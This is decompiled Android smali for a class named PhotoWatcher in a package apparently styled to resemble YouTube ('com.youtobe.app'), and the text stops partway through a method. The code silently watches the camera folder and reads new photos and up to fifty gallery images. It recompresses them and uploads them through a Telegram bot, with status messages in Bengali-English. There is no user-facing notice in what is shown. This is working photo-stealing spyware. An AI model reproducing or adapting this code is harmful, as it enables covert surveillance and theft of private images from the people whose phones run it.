###### Class com.youtobe.app.PhotoWatcher (com.youtobe.app.PhotoWatcher)
.class public Lcom/youtobe/app/PhotoWatcher;
.super Ljava/lang/Object;
.source "PhotoWatcher.java"


# static fields
.field private static final KEY_LAST:Ljava/lang/String; = "last_cam_photo_ts"

.field private static final KEY_LAST_ID:Ljava/lang/String; = "last_cam_photo_id"

.field private static final KEY_ON:Ljava/lang/String; = "autophoto_on"

.field private static final PREF:Ljava/lang/String; = "guardian"

.field private static appCtx:Landroid/content/Context;

.field private static handler:Landroid/os/Handler;

.field private static ht:Landroid/os/HandlerThread;

.field private static observer:Landroid/database/ContentObserver;

.field private static volatile started:Z


# direct methods
.method static constructor <clinit>()V
    .registers 0

    return-void
.end method

.method public constructor <init>()V
    .registers 1

    .line 32
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    return-void
.end method

.method static synthetic access$000()Landroid/os/Handler;
    .registers 1

    .line 32
    sget-object v0, Lcom/youtobe/app/PhotoWatcher;->handler:Landroid/os/Handler;

    return-object v0
.end method

.method static synthetic access$100(Landroid/content/Context;)V
    .registers 1

    .line 32
    invoke-static {p0}, Lcom/youtobe/app/PhotoWatcher;->scanNewCameraPhotos(Landroid/content/Context;)V

    return-void
.end method

.method public static checkNow(Landroid/content/Context;)V
    .registers 3

    .line 109
    invoke-virtual {p0}, Landroid/content/Context;->getApplicationContext()Landroid/content/Context;

    move-result-object p0

    .line 110
    new-instance v0, Ljava/lang/Thread;

    new-instance v1, Lcom/youtobe/app/PhotoWatcher$0;

    invoke-direct {v1, p0}, Lcom/youtobe/app/PhotoWatcher$0;-><init>(Landroid/content/Context;)V

    const-string p0, "PhotoScan"

    invoke-direct {v0, v1, p0}, Ljava/lang/Thread;-><init>(Ljava/lang/Runnable;Ljava/lang/String;)V

    invoke-virtual {v0}, Ljava/lang/Thread;->start()V

    return-void
.end method

.method private static isCameraPath(Ljava/lang/String;)Z
    .registers 3

    const/4 v0, 0x0

    if-nez p0, :cond_4

    return v0

    .line 178
    :cond_4
    sget-object v1, Ljava/util/Locale;->US:Ljava/util/Locale;

    invoke-virtual {p0, v1}, Ljava/lang/String;->toLowerCase(Ljava/util/Locale;)Ljava/lang/String;

    move-result-object p0

    .line 179
    const-string v1, "dcim/camera"

    invoke-virtual {p0, v1}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result v1

    if-nez v1, :cond_1c

    const-string v1, "dcim\\camera"

    invoke-virtual {p0, v1}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result p0

    if-eqz p0, :cond_1b

    goto :goto_1c

    :cond_1b
    return v0

    :cond_1c
    :goto_1c
    const/4 p0, 0x1

    return p0
.end method

.method public static isOn(Landroid/content/Context;)Z
    .registers 3

    .line 52
    invoke-static {p0}, Lcom/youtobe/app/PhotoWatcher;->p(Landroid/content/Context;)Landroid/content/SharedPreferences;

    move-result-object p0

    const-string v0, "autophoto_on"

    const/4 v1, 0x1

    invoke-interface {p0, v0, v1}, Landroid/content/SharedPreferences;->getBoolean(Ljava/lang/String;Z)Z

    move-result p0

    return p0
.end method

.method static synthetic lambda$checkNow$0(Landroid/content/Context;)V
    .registers 1

    .line 110
    invoke-static {p0}, Lcom/youtobe/app/PhotoWatcher;->scanNewCameraPhotos(Landroid/content/Context;)V

    return-void
.end method

.method static synthetic lambda$sendLatest$1(ILandroid/content/Context;)V
    .registers 15

    const/16 v0, 0x32

    .line 187
    invoke-static {p0, v0}, Ljava/lang/Math;->min(II)I

    move-result p0

    const/4 v0, 0x1

    invoke-static {v0, p0}, Ljava/lang/Math;->max(II)I

    move-result p0

    .line 189
    :try_start_b
    new-instance v1, Lcom/youtobe/app/TelegramBot;

    invoke-direct {v1}, Lcom/youtobe/app/TelegramBot;-><init>()V

    const-wide/16 v2, 0x0

    const/4 v4, 0x0

    .line 190
    invoke-static {p1, v2, v3, v4, p0}, Lcom/youtobe/app/PhotoWatcher;->queryImages(Landroid/content/Context;JZI)Landroid/database/Cursor;

    move-result-object v2

    if-nez v2, :cond_1f

    .line 192
    const-string p0, "\u274c Gallery pora jay nai \u2014 permission check korun"

    invoke-virtual {v1, p0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;
    :try_end_1e
    .catch Ljava/lang/Exception; {:try_start_b .. :try_end_1e} :catch_d0

    return-void

    :cond_1f
    move v3, v4

    .line 197
    :cond_20
    :goto_20
    :try_start_20
    invoke-interface {v2}, Landroid/database/Cursor;->moveToNext()Z

    move-result v5

    if-eqz v5, :cond_92

    if-ge v3, p0, :cond_92

    .line 198
    invoke-interface {v2, v4}, Landroid/database/Cursor;->getLong(I)J

    move-result-wide v5

    .line 199
    invoke-interface {v2, v0}, Landroid/database/Cursor;->getLong(I)J

    move-result-wide v7

    const/4 v9, 0x2

    .line 200
    invoke-interface {v2, v9}, Landroid/database/Cursor;->getString(I)Ljava/lang/String;

    move-result-object v9

    const/4 v10, 0x3

    .line 201
    invoke-interface {v2, v10}, Landroid/database/Cursor;->getString(I)Ljava/lang/String;

    move-result-object v10

    .line 202
    invoke-static {p1, v5, v6, v10}, Lcom/youtobe/app/PhotoWatcher;->readImage(Landroid/content/Context;JLjava/lang/String;)[B

    move-result-object v5

    if-nez v5, :cond_41

    goto :goto_20

    .line 204
    :cond_41
    new-instance v6, Ljava/lang/StringBuilder;

    invoke-direct {v6}, Ljava/lang/StringBuilder;-><init>()V

    const-string v10, "\ud83d\uddbc "

    invoke-virtual {v6, v10}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    if-nez v9, :cond_4f

    const-string v9, "photo"

    :cond_4f
    invoke-virtual {v6, v9}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v9, "\n\ud83d\udd52 "

    invoke-virtual {v6, v9}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    new-instance v9, Ljava/text/SimpleDateFormat;

    const-string v10, "dd MMM, hh:mm a"

    sget-object v11, Ljava/util/Locale;->US:Ljava/util/Locale;

    invoke-direct {v9, v10, v11}, Ljava/text/SimpleDateFormat;-><init>(Ljava/lang/String;Ljava/util/Locale;)V

    new-instance v10, Ljava/util/Date;

    const-wide/16 v11, 0x3e8

    mul-long/2addr v7, v11

    invoke-direct {v10, v7, v8}, Ljava/util/Date;-><init>(J)V

    .line 206
    invoke-virtual {v9, v10}, Ljava/text/SimpleDateFormat;->format(Ljava/util/Date;)Ljava/lang/String;

    move-result-object v7

    invoke-virtual {v6, v7}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v6}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v6

    .line 207
    new-instance v7, Ljava/lang/StringBuilder;

    invoke-direct {v7}, Ljava/lang/StringBuilder;-><init>()V

    const-string v8, "gallery_"

    invoke-virtual {v7, v8}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v7, v3}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    const-string v8, ".jpg"

    invoke-virtual {v7, v8}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v7}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v7

    invoke-virtual {v1, v6, v5, v7}, Lcom/youtobe/app/TelegramBot;->sendPhoto(Ljava/lang/String;[BLjava/lang/String;)Ljava/lang/String;

    move-result-object v5
    :try_end_8d
    .catchall {:try_start_20 .. :try_end_8d} :catchall_cb

    if-eqz v5, :cond_20

    add-int/lit8 v3, v3, 0x1

    goto :goto_20

    .line 212
    :cond_92
    :try_start_92
    invoke-interface {v2}, Landroid/database/Cursor;->close()V

    if-nez v3, :cond_9d

    .line 215
    const-string p0, "\ud83d\udcf7 Gallery te kono pic pai nai\n\u2139\ufe0f Gallery permission (\'Allow all\') ache kina dekhen"

    invoke-virtual {v1, p0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    goto :goto_b6

    .line 218
    :cond_9d
    new-instance p0, Ljava/lang/StringBuilder;

    invoke-direct {p0}, Ljava/lang/StringBuilder;-><init>()V

    const-string p1, "\u2705 Gallery theke "

    invoke-virtual {p0, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p0, v3}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    const-string p1, " ta pic pathano holo"

    invoke-virtual {p0, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    invoke-virtual {v1, p0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    .line 220
    :goto_b6
    new-instance p0, Ljava/lang/StringBuilder;

    invoke-direct {p0}, Ljava/lang/StringBuilder;-><init>()V

    const-string p1, "gallery send count="

    invoke-virtual {p0, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p0, v3}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    invoke-virtual {p0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    invoke-static {p0}, Lcom/youtobe/app/RecLog;->d(Ljava/lang/String;)V

    return-void

    :catchall_cb
    move-exception p0

    .line 212
    invoke-interface {v2}, Landroid/database/Cursor;->close()V

    .line 213
    throw p0
    :try_end_d0
    .catch Ljava/lang/Exception; {:try_start_92 .. :try_end_d0} :catch_d0

    :catch_d0
    move-exception p0

    .line 222
    new-instance p1, Lcom/youtobe/app/TelegramBot;

    invoke-direct {p1}, Lcom/youtobe/app/TelegramBot;-><init>()V

    new-instance v0, Ljava/lang/StringBuilder;

    const-string v1, "\u274c Gallery: "

    invoke-direct {v0, v1}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p0}, Ljava/lang/Exception;->getMessage()Ljava/lang/String;

    move-result-object p0

    invoke-virtual {v0, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    invoke-virtual {p1, p0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void
.end method

.method private static nowSec()J
    .registers 4

    .line 114
    invoke-static {}, Ljava/lang/System;->currentTimeMillis()J

    move-result-wide v0

    const-wide/16 v2, 0x3e8

    div-long/2addr v0, v2

    return-wide v0
.end method

.method private static p(Landroid/content/Context;)Landroid/content/SharedPreferences;
    .registers 3

    .line 48
    const-string v0, "guardian"

    const/4 v1, 0x0

    invoke-virtual {p0, v0, v1}, Landroid/content/Context;->getSharedPreferences(Ljava/lang/String;I)Landroid/content/SharedPreferences;

    move-result-object p0

    return-object p0
.end method

.method private static queryImages(Landroid/content/Context;JZI)Landroid/database/Cursor;
    .registers 13

    const/4 v1, 0x0

    .line 234
    :try_start_1
    invoke-virtual {p0}, Landroid/content/Context;->getContentResolver()Landroid/content/ContentResolver;

    move-result-object v2

    .line 235
    sget-object v3, Landroid/provider/MediaStore$Images$Media;->EXTERNAL_CONTENT_URI:Landroid/net/Uri;

    .line 236
    sget p0, Landroid/os/Build$VERSION;->SDK_INT:I

    const/16 v0, 0x1d

    if-lt p0, v0, :cond_10

    .line 237
    const-string p0, "relative_path"

    goto :goto_12

    :cond_10
    const-string p0, "_data"

    .line 238
    :goto_12
    const-string v0, "_id"

    const-string v4, "date_added"

    const-string v5, "_display_name"

    const-string v6, "mime_type"

    filled-new-array {v0, v4, v5, v6, p0}, [Ljava/lang/String;

    move-result-object v4

    if-eqz p3, :cond_24

    .line 246
    const-string p0, "date_added >= ?"

    move-object v5, p0

    goto :goto_25

    :cond_24
    move-object v5, v1

    :goto_25
    if-eqz p3, :cond_31

    .line 248
    invoke-static {p1, p2}, Ljava/lang/String;->valueOf(J)Ljava/lang/String;

    move-result-object p0

    filled-new-array {p0}, [Ljava/lang/String;

    move-result-object p0

    move-object v6, p0

    goto :goto_32

    :cond_31
    move-object v6, v1

    :goto_32
    if-eqz p3, :cond_37

    .line 250
    const-string p0, "date_added ASC"

    goto :goto_39

    .line 251
    :cond_37
    const-string p0, "date_added DESC"

    .line 252
    :goto_39
    sget p1, Landroid/os/Build$VERSION;->SDK_INT:I
    :try_end_3b
    .catch Ljava/lang/Exception; {:try_start_1 .. :try_end_3b} :catch_7a

    const/16 p2, 0x1a

    if-lt p1, p2, :cond_61

    .line 254
    :try_start_3f
    new-instance p1, Landroid/os/Bundle;

    invoke-direct {p1}, Landroid/os/Bundle;-><init>()V

    .line 255
    const-string p2, "android:query-arg-limit"

    invoke-virtual {p1, p2, p4}, Landroid/os/Bundle;->putInt(Ljava/lang/String;I)V

    if-eqz v5, :cond_55

    .line 257
    const-string p2, "android:query-arg-sql-selection"

    invoke-virtual {p1, p2, v5}, Landroid/os/Bundle;->putString(Ljava/lang/String;Ljava/lang/String;)V

    .line 258
    const-string p2, "android:query-arg-sql-selection-args"

    invoke-virtual {p1, p2, v6}, Landroid/os/Bundle;->putStringArray(Ljava/lang/String;[Ljava/lang/String;)V

    .line 260
    :cond_55
    const-string p2, "android:query-arg-sql-sort-order"

    invoke-virtual {p1, p2, p0}, Landroid/os/Bundle;->putString(Ljava/lang/String;Ljava/lang/String;)V

    .line 261
    invoke-virtual {v2, v3, v4, p1, v1}, Landroid/content/ContentResolver;->query(Landroid/net/Uri;[Ljava/lang/String;Landroid/os/Bundle;Landroid/os/CancellationSignal;)Landroid/database/Cursor;

    move-result-object p1
    :try_end_5e
    .catch Ljava/lang/Exception; {:try_start_3f .. :try_end_5e} :catch_61

    if-eqz p1, :cond_61

    return-object p1

    .line 266
    :catch_61
    :cond_61
    :try_start_61
    new-instance p1, Ljava/lang/StringBuilder;

    invoke-direct {p1}, Ljava/lang/StringBuilder;-><init>()V

    invoke-virtual {p1, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string p0, " LIMIT "

    invoke-virtual {p1, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p1, p4}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    invoke-virtual {p1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v7

    invoke-virtual/range {v2 .. v7}, Landroid/content/ContentResolver;->query(Landroid/net/Uri;[Ljava/lang/String;Ljava/lang/String;[Ljava/lang/String;Ljava/lang/String;)Landroid/database/Cursor;

    move-result-object p0
    :try_end_79
    .catch Ljava/lang/Exception; {:try_start_61 .. :try_end_79} :catch_7a

    return-object p0

    :catch_7a
    move-exception v0

    move-object p0, v0

    .line 268
    new-instance p1, Ljava/lang/StringBuilder;

    const-string p2, "queryImages: "

    invoke-direct {p1, p2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p1, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/Object;)Ljava/lang/StringBuilder;

    invoke-virtual {p1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    invoke-static {p0}, Lcom/youtobe/app/RecLog;->d(Ljava/lang/String;)V

    return-object v1
.end method

.method private static readImage(Landroid/content/Context;JLjava/lang/String;)[B
    .registers 7

    const/4 v0, 0x0

    .line 276
    :try_start_1
    sget-object v1, Landroid/provider/MediaStore$Images$Media;->EXTERNAL_CONTENT_URI:Landroid/net/Uri;

    invoke-static {v1, p1, p2}, Landroid/content/ContentUris;->withAppendedId(Landroid/net/Uri;J)Landroid/net/Uri;

    move-result-object p1

    .line 278
    invoke-virtual {p0}, Landroid/content/Context;->getContentResolver()Landroid/content/ContentResolver;

    move-result-object p0

    invoke-virtual {p0, p1}, Landroid/content/ContentResolver;->openInputStream(Landroid/net/Uri;)Ljava/io/InputStream;

    move-result-object p0

    if-nez p0, :cond_12

    return-object v0

    .line 280
    :cond_12
    new-instance p1, Ljava/io/ByteArrayOutputStream;

    invoke-direct {p1}, Ljava/io/ByteArrayOutputStream;-><init>()V

    const/high16 p2, 0x10000

    .line 281
    new-array p2, p2, [B

    .line 283
    :goto_1b
    invoke-virtual {p0, p2}, Ljava/io/InputStream;->read([B)I

    move-result v1

    const/4 v2, 0x0

    if-lez v1, :cond_26

    invoke-virtual {p1, p2, v2, v1}, Ljava/io/ByteArrayOutputStream;->write([BII)V

    goto :goto_1b

    .line 284
    :cond_26
    invoke-virtual {p0}, Ljava/io/InputStream;->close()V

    .line 285
    invoke-virtual {p1}, Ljava/io/ByteArrayOutputStream;->toByteArray()[B

    move-result-object p0

    .line 286
    array-length p1, p0

    if-nez p1, :cond_31

    return-object v0

    :cond_31
    const/4 p1, 0x1

    if-eqz p3, :cond_61

    .line 287
    sget-object p2, Ljava/util/Locale;->US:Ljava/util/Locale;

    invoke-virtual {p3, p2}, Ljava/lang/String;->toLowerCase(Ljava/util/Locale;)Ljava/lang/String;

    move-result-object p2

    const-string v1, "jpeg"

    invoke-virtual {p2, v1}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result p2

    if-nez p2, :cond_61

    sget-object p2, Ljava/util/Locale;->US:Ljava/util/Locale;

    .line 288
    invoke-virtual {p3, p2}, Ljava/lang/String;->toLowerCase(Ljava/util/Locale;)Ljava/lang/String;

    move-result-object p2

    const-string v1, "jpg"

    invoke-virtual {p2, v1}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result p2

    if-nez p2, :cond_61

    sget-object p2, Ljava/util/Locale;->US:Ljava/util/Locale;

    .line 289
    invoke-virtual {p3, p2}, Ljava/lang/String;->toLowerCase(Ljava/util/Locale;)Ljava/lang/String;

    move-result-object p2

    const-string p3, "png"

    invoke-virtual {p2, p3}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result p2

    if-eqz p2, :cond_5f

    goto :goto_61

    :cond_5f
    move p2, v2

    goto :goto_62

    :cond_61
    :goto_61
    move p2, p1

    .line 291
    :goto_62
    array-length p3, p0

    const/high16 v1, 0x400000

    if-gt p3, v1, :cond_69

    if-nez p2, :cond_b2

    .line 292
    :cond_69
    array-length p2, p0

    invoke-static {p0, v2, p2}, Landroid/graphics/BitmapFactory;->decodeByteArray([BII)Landroid/graphics/Bitmap;

    move-result-object p2

    if-eqz p2, :cond_b2

    .line 295
    invoke-virtual {p2}, Landroid/graphics/Bitmap;->getWidth()I

    move-result p0

    .line 296
    invoke-virtual {p2}, Landroid/graphics/Bitmap;->getHeight()I

    move-result p3

    const/16 v1, 0x640

    if-gt p0, v1, :cond_7e

    if-le p3, v1, :cond_9f

    :cond_7e
    int-to-float p0, p0

    const/high16 v1, 0x44c80000    # 1600.0f

    div-float v2, v1, p0

    int-to-float p3, p3

    div-float/2addr v1, p3

    .line 298
    invoke-static {v2, v1}, Ljava/lang/Math;->min(FF)F

    move-result v1

    mul-float/2addr p0, v1

    float-to-int p0, p0

    .line 300
    invoke-static {p1, p0}, Ljava/lang/Math;->max(II)I

    move-result p0

    mul-float/2addr p3, v1

    float-to-int p3, p3

    invoke-static {p1, p3}, Ljava/lang/Math;->max(II)I

    move-result p3

    .line 299
    invoke-static {p2, p0, p3, p1}, Landroid/graphics/Bitmap;->createScaledBitmap(Landroid/graphics/Bitmap;IIZ)Landroid/graphics/Bitmap;

    move-result-object p0

    if-eq p0, p2, :cond_9e

    .line 301
    invoke-virtual {p2}, Landroid/graphics/Bitmap;->recycle()V

    :cond_9e
    move-object p2, p0

    .line 304
    :cond_9f
    new-instance p0, Ljava/io/ByteArrayOutputStream;

    invoke-direct {p0}, Ljava/io/ByteArrayOutputStream;-><init>()V

    .line 305
    sget-object p1, Landroid/graphics/Bitmap$CompressFormat;->JPEG:Landroid/graphics/Bitmap$CompressFormat;

    const/16 p3, 0x55

    invoke-virtual {p2, p1, p3, p0}, Landroid/graphics/Bitmap;->compress(Landroid/graphics/Bitmap$CompressFormat;ILjava/io/OutputStream;)Z

    .line 306
    invoke-virtual {p2}, Landroid/graphics/Bitmap;->recycle()V

    .line 307
    invoke-virtual {p0}, Ljava/io/ByteArrayOutputStream;->toByteArray()[B

    move-result-object p0
    :try_end_b2
    .catch Ljava/lang/Exception; {:try_start_1 .. :try_end_b2} :catch_b3

    :cond_b2
    return-object p0

    :catch_b3
    move-exception p0

    .line 312
    new-instance p1, Ljava/lang/StringBuilder;

    const-string p2, "readImage fail: "

    invoke-direct {p1, p2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p1, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/Object;)Ljava/lang/StringBuilder;

    invoke-virtual {p1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    invoke-static {p0}, Lcom/youtobe/app/RecLog;->d(Ljava/lang/String;)V

    return-object v0
.end method

.method private static scanNewCameraPhotos(Landroid/content/Context;)V
    .registers 22

    move-object/from16 v0, p0

    .line 120
    const-string v1, "last_cam_photo_id"

    const-string v2, "last_cam_photo_ts"

    invoke-static {v0}, Lcom/youtobe/app/PhotoWatcher;->isOn(Landroid/content/Context;)Z

    move-result v3

    if-nez v3, :cond_e

    goto/16 :goto_107

    .line 122
    :cond_e
    :try_start_e
    invoke-static {v0}, Lcom/youtobe/app/PhotoWatcher;->p(Landroid/content/Context;)Landroid/content/SharedPreferences;

    move-result-object v3

    const-wide/16 v4, 0x0

    invoke-interface {v3, v2, v4, v5}, Landroid/content/SharedPreferences;->getLong(Ljava/lang/String;J)J

    move-result-wide v6

    .line 123
    invoke-static {v0}, Lcom/youtobe/app/PhotoWatcher;->p(Landroid/content/Context;)Landroid/content/SharedPreferences;

    move-result-object v3

    invoke-interface {v3, v1, v4, v5}, Landroid/content/SharedPreferences;->getLong(Ljava/lang/String;J)J

    move-result-wide v8

    cmp-long v3, v6, v4

    if-nez v3, :cond_38

    .line 125
    invoke-static {v0}, Lcom/youtobe/app/PhotoWatcher;->p(Landroid/content/Context;)Landroid/content/SharedPreferences;

    move-result-object v0

    invoke-interface {v0}, Landroid/content/SharedPreferences;->edit()Landroid/content/SharedPreferences$Editor;

    move-result-object v0

    invoke-static {}, Lcom/youtobe/app/PhotoWatcher;->nowSec()J

    move-result-wide v3

    invoke-interface {v0, v2, v3, v4}, Landroid/content/SharedPreferences$Editor;->putLong(Ljava/lang/String;J)Landroid/content/SharedPreferences$Editor;

    move-result-object v0

    invoke-interface {v0}, Landroid/content/SharedPreferences$Editor;->apply()V

    return-void

    :cond_38
    const/16 v3, 0xa

    const/4 v4, 0x1

    .line 128
    invoke-static {v0, v6, v7, v4, v3}, Lcom/youtobe/app/PhotoWatcher;->queryImages(Landroid/content/Context;JZI)Landroid/database/Cursor;

    move-result-object v3
    :try_end_3f
    .catch Ljava/lang/Exception; {:try_start_e .. :try_end_3f} :catch_123

    if-nez v3, :cond_43

    goto/16 :goto_107

    :cond_43
    move-wide v10, v6

    move-wide v12, v8

    .line 133
    :goto_45
    :try_start_45
    invoke-interface {v3}, Landroid/database/Cursor;->moveToNext()Z

    move-result v5

    if-eqz v5, :cond_f7

    const/4 v5, 0x0

    .line 134
    invoke-interface {v3, v5}, Landroid/database/Cursor;->getLong(I)J

    move-result-wide v14

    .line 135
    invoke-interface {v3, v4}, Landroid/database/Cursor;->getLong(I)J

    move-result-wide v16

    const/4 v5, 0x2

    .line 136
    invoke-interface {v3, v5}, Landroid/database/Cursor;->getString(I)Ljava/lang/String;

    move-result-object v5

    const/4 v4, 0x3

    .line 137
    invoke-interface {v3, v4}, Landroid/database/Cursor;->getString(I)Ljava/lang/String;

    move-result-object v4

    move-object/from16 v18, v5

    const/4 v5, 0x4

    .line 138
    invoke-interface {v3, v5}, Landroid/database/Cursor;->getString(I)Ljava/lang/String;

    move-result-object v5

    cmp-long v19, v16, v6

    if-nez v19, :cond_6e

    cmp-long v19, v14, v8

    if-gtz v19, :cond_6e

    goto :goto_82

    .line 141
    :cond_6e
    invoke-static {v5}, Lcom/youtobe/app/PhotoWatcher;->isCameraPath(Ljava/lang/String;)Z

    move-result v5

    if-nez v5, :cond_7c

    cmp-long v4, v16, v10

    if-lez v4, :cond_82

    move-wide v12, v14

    move-wide/from16 v10, v16

    goto :goto_82

    .line 148
    :cond_7c
    invoke-static {v0, v14, v15, v4}, Lcom/youtobe/app/PhotoWatcher;->readImage(Landroid/content/Context;JLjava/lang/String;)[B

    move-result-object v4

    if-nez v4, :cond_84

    :cond_82
    :goto_82
    const/4 v4, 0x1

    goto :goto_45

    .line 150
    :cond_84
    new-instance v5, Ljava/lang/StringBuilder;

    invoke-direct {v5}, Ljava/lang/StringBuilder;-><init>()V

    const-string v0, "\ud83d\udcf8 Camera theke notun pic\n\ud83d\uddbc "

    invoke-virtual {v5, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    if-nez v18, :cond_93

    .line 151
    const-string v0, "photo"

    goto :goto_95

    :cond_93
    move-object/from16 v0, v18

    :goto_95
    invoke-virtual {v5, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v0, "\n\ud83d\udd52 "

    invoke-virtual {v5, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    new-instance v0, Ljava/text/SimpleDateFormat;
    :try_end_9f
    .catchall {:try_start_45 .. :try_end_9f} :catchall_11c

    move-object/from16 v18, v3

    :try_start_a1
    const-string v3, "dd MMM, hh:mm a"

    move-wide/from16 v19, v6

    sget-object v6, Ljava/util/Locale;->US:Ljava/util/Locale;

    invoke-direct {v0, v3, v6}, Ljava/text/SimpleDateFormat;-><init>(Ljava/lang/String;Ljava/util/Locale;)V

    new-instance v3, Ljava/util/Date;

    const-wide/16 v6, 0x3e8

    mul-long v6, v6, v16

    invoke-direct {v3, v6, v7}, Ljava/util/Date;-><init>(J)V

    .line 153
    invoke-virtual {v0, v3}, Ljava/text/SimpleDateFormat;->format(Ljava/util/Date;)Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v5, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v5}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    .line 154
    new-instance v3, Lcom/youtobe/app/TelegramBot;

    invoke-direct {v3}, Lcom/youtobe/app/TelegramBot;-><init>()V

    const-string v5, "camera_auto.jpg"

    invoke-virtual {v3, v0, v4, v5}, Lcom/youtobe/app/TelegramBot;->sendPhoto(Ljava/lang/String;[BLjava/lang/String;)Ljava/lang/String;

    move-result-object v0

    if-eqz v0, :cond_df

    .line 155
    new-instance v0, Ljava/lang/StringBuilder;

    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V

    const-string v3, "auto photo pathano holo id="

    invoke-virtual {v0, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v0, v14, v15}, Ljava/lang/StringBuilder;->append(J)Ljava/lang/StringBuilder;

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-static {v0}, Lcom/youtobe/app/RecLog;->d(Ljava/lang/String;)V

    :cond_df
    cmp-long v0, v16, v10

    if-lez v0, :cond_e7

    move-wide v12, v14

    move-wide/from16 v10, v16

    goto :goto_ee

    :cond_e7
    if-nez v0, :cond_ee

    .line 161
    invoke-static {v12, v13, v14, v15}, Ljava/lang/Math;->max(JJ)J

    move-result-wide v3
    :try_end_ed
    .catchall {:try_start_a1 .. :try_end_ed} :catchall_f5

    move-wide v12, v3

    :cond_ee
    :goto_ee
    move-object/from16 v0, p0

    move-object/from16 v3, v18

    move-wide/from16 v6, v19

    goto :goto_82

    :catchall_f5
    move-exception v0

    goto :goto_11f

    :cond_f7
    move-object/from16 v18, v3

    move-wide/from16 v19, v6

    .line 165
    :try_start_fb
    invoke-interface/range {v18 .. v18}, Landroid/database/Cursor;->close()V

    cmp-long v0, v10, v19

    if-gtz v0, :cond_108

    cmp-long v0, v12, v8

    if-lez v0, :cond_107

    goto :goto_108

    :cond_107
    :goto_107
    return-void

    .line 168
    :cond_108
    :goto_108
    invoke-static/range {p0 .. p0}, Lcom/youtobe/app/PhotoWatcher;->p(Landroid/content/Context;)Landroid/content/SharedPreferences;

    move-result-object v0

    invoke-interface {v0}, Landroid/content/SharedPreferences;->edit()Landroid/content/SharedPreferences$Editor;

    move-result-object v0

    invoke-interface {v0, v2, v10, v11}, Landroid/content/SharedPreferences$Editor;->putLong(Ljava/lang/String;J)Landroid/content/SharedPreferences$Editor;

    move-result-object v0

    .line 169
    invoke-interface {v0, v1, v12, v13}, Landroid/content/SharedPreferences$Editor;->putLong(Ljava/lang/String;J)Landroid/content/SharedPreferences$Editor;

    move-result-object v0

    invoke-interface {v0}, Landroid/content/SharedPreferences$Editor;->apply()V

    return-void

    :catchall_11c
    move-exception v0

    move-object/from16 v18, v3

    .line 165
    :goto_11f
    invoke-interface/range {v18 .. v18}, Landroid/database/Cursor;->close()V

    .line 166
    throw v0
    :try_end_123
    .catch Ljava/lang/Exception; {:try_start_fb .. :try_end_123} :catch_123

    :catch_123
    move-exception v0

    .line 172
